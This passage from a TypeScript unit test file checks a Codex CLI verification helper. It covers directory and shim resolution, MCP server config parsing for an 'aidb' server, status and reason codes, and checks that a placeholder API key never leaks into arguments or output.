        ANDROID_ROOT: '/system',
        ANDROID_DATA: '/data',
        HOME: '/run/cwd',
        CODEX_HOME: '/run/home',
        TMPDIR: '/run/tmp',
        AIDB_API_KEY: SECRET,
      });
      expect(verify.codexArgv('/rt/v1/codex_tui', ['features', 'list'])).toEqual(['/rt/v1/codex_tui', '-c', 'features.shell_snapshot=false', 'features', 'list']);
      const ex = verify.execArgs('/run/cwd', 'p');
      expect(ex.slice(0, 3)).toEqual(['exec', '--json', '--skip-git-repo-check']);
      expect(ex).toContain('read-only');
      expect(ex[ex.length - 1]).toBe('p');
      expect(ex.join(' ')).not.toContain(SECRET);
    });

    describe('main: early paths emit one line with a reason', () => {
      let home: string;
      let lib: string;
      let linker: string;
      beforeEach(() => {
        home = path.join(dir, 'home');
        lib = path.join(dir, 'lib');
        fs.mkdirSync(path.join(home, '.shelly', 'agents'), { recursive: true });
        fs.mkdirSync(path.join(home, '.codex'), { recursive: true });
        fs.mkdirSync(lib, { recursive: true });
        fs.writeFileSync(path.join(home, '.shelly', 'agents', '.env'), `AIDB_API_KEY=${SECRET}\n`);
        fs.writeFileSync(path.join(lib, 'libexec_wrapper.so'), '');
        fs.writeFileSync(path.join(lib, 'codex_tui'), '');
        linker = path.join(dir, 'linker64');
        fs.writeFileSync(linker, '');
      });
      const runMain = (over: Record<string, unknown> = {}) => {
        const lines: any[] = [];
        verify.main({ name: 'AIDB_API_KEY', env: { HOME: home, SHELLY_LIB_DIR: lib }, linker, execPath: path.join(dir, 'nowhere', 'node'), emit: (o: unknown) => lines.push(o), ...over });
        expect(lines).toHaveLength(1);
        expect(JSON.stringify(lines[0])).not.toContain(SECRET);
        expect(Number.isInteger(lines[0].elapsedMs)).toBe(true);
        return lines[0];
      };
      const config = (text: string) => fs.writeFileSync(path.join(home, '.codex', 'config.toml'), text);
      const server = '[mcp_servers.aidb]\nurl = "https://aidb.example.com/mcp"\nbearer_token_env_var = "AIDB_API_KEY"\n';

      it('invalid name and missing key carry no reason', () => {
        const a = runMain({ name: 'OTHER' });
        expect(a.status).toBe('invalid_name');
        expect(a.reason).toBeUndefined();
        fs.writeFileSync(path.join(home, '.shelly', 'agents', '.env'), 'OTHER=1\n');
        expect(runMain()).toMatchObject({ status: 'env_missing' });
      });

      // lstat under a regular file is ENOTDIR on POSIX (ENOENT on Windows).
      (process.platform === 'win32' ? it.skip : it)('an unreadable halt file → halted / halted_file_unreadable', () => {
        const agents = path.join(home, '.shelly', 'agents');
        fs.rmSync(agents, { recursive: true, force: true });
        fs.writeFileSync(agents, 'not a dir');
        expect(runMain()).toMatchObject({ status: 'halted', reason: 'halted_file_unreadable' });
      });

      it('codex_tui missing → codex_missing / shim_missing', () => {
        fs.rmSync(path.join(lib, 'codex_tui'));
        expect(runMain()).toMatchObject({ status: 'codex_missing', reason: 'shim_missing' });
      });

      it('no lib dir with libexec_wrapper.so → shim_missing', () => {
        fs.rmSync(path.join(lib, 'libexec_wrapper.so'));
        expect(runMain()).toMatchObject({ status: 'codex_missing', reason: 'shim_missing' });
      });

      it('no linker → shim_missing', () => {
        expect(runMain({ linker: path.join(dir, 'no-linker') })).toMatchObject({ status: 'codex_missing', reason: 'shim_missing' });
      });

      it('agent-current with .healthy and manifest.json is preferred over the bundled codex_tui', () => {
        const ac = path.join(home, '.shelly-runtime', 'codex', 'agent-current');
        fs.mkdirSync(ac, { recursive: true });
        for (const f of ['codex_tui', 'manifest.json']) fs.writeFileSync(path.join(ac, f), '');
        expect(verify.resolveCodexTui(home, lib)).toBe(path.join(lib, 'codex_tui'));
        fs.writeFileSync(path.join(ac, '.healthy'), '');
        expect(verify.resolveCodexTui(home, lib)).toBe(path.join(fs.realpathSync(ac), 'codex_tui'));
        expect(verify.resolveCodexTui('', path.join(dir, 'none'))).toBe('');
      });

      it('resolveLibDir: SHELLY_LIB_DIR, else the node dir, else LD_LIBRARY_PATH', () => {
        expect(verify.resolveLibDir({ SHELLY_LIB_DIR: lib }, '/x/node')).toBe(lib);
        expect(verify.resolveLibDir({}, path.join(lib, 'node'))).toBe(lib);
        expect(verify.resolveLibDir({ SHELLY_LIB_DIR: path.join(dir, 'none') }, path.join(lib, 'node'))).toBe(lib);
        expect(verify.resolveLibDir({}, path.join(dir, 'none', 'node'))).toBe('');
      });

      it('config missing → config_missing', () => {
        expect(runMain()).toMatchObject({ status: 'codex_failed', reason: 'config_missing' });
      });

      it('no aidb table → server_table_missing', () => {
        config('model = "gpt-5.5"\n[mcp_servers.other]\nurl = "https://x"\n');
        expect(runMain()).toMatchObject({ status: 'codex_failed', reason: 'server_table_missing' });
      });

      it('an unreadable aidb table → server_table_unsupported', () => {
        config('model = "gpt-5.5"\n[mcp_servers]\naidb = { url = "https://a" }\n');
        expect(runMain()).toMatchObject({ status: 'codex_failed', reason: 'server_table_unsupported' });
      });

      it('auth not via bearer_token_env_var → server_auth_unsupported; disabled → server_disabled', () => {
        config('model = "gpt-5.5"\n[mcp_servers.aidb]\nurl = "https://aidb.example.com/mcp"\n');
        expect(runMain()).toMatchObject({ status: 'codex_failed', reason: 'server_auth_unsupported' });
        config(`model = "gpt-5.5"\n${server}enabled = false\n`);
        expect(runMain()).toMatchObject({ status: 'codex_failed', reason: 'server_disabled' });
      });

      it('no model in config.toml nor article-pipelines.json → model_missing', () => {
        config(server);
        const l = runMain();
        expect(l).toMatchObject({ status: 'codex_failed', reason: 'model_missing' });
        expect(verify.VERIFY_REASONS).toContain(l.reason);
        expect(Object.keys(l).sort()).toEqual(['completedCalls', 'elapsedMs', 'reason', 'resultChars', 'status', 'titles', 'toolCalls']);
      });
    });
  });
});
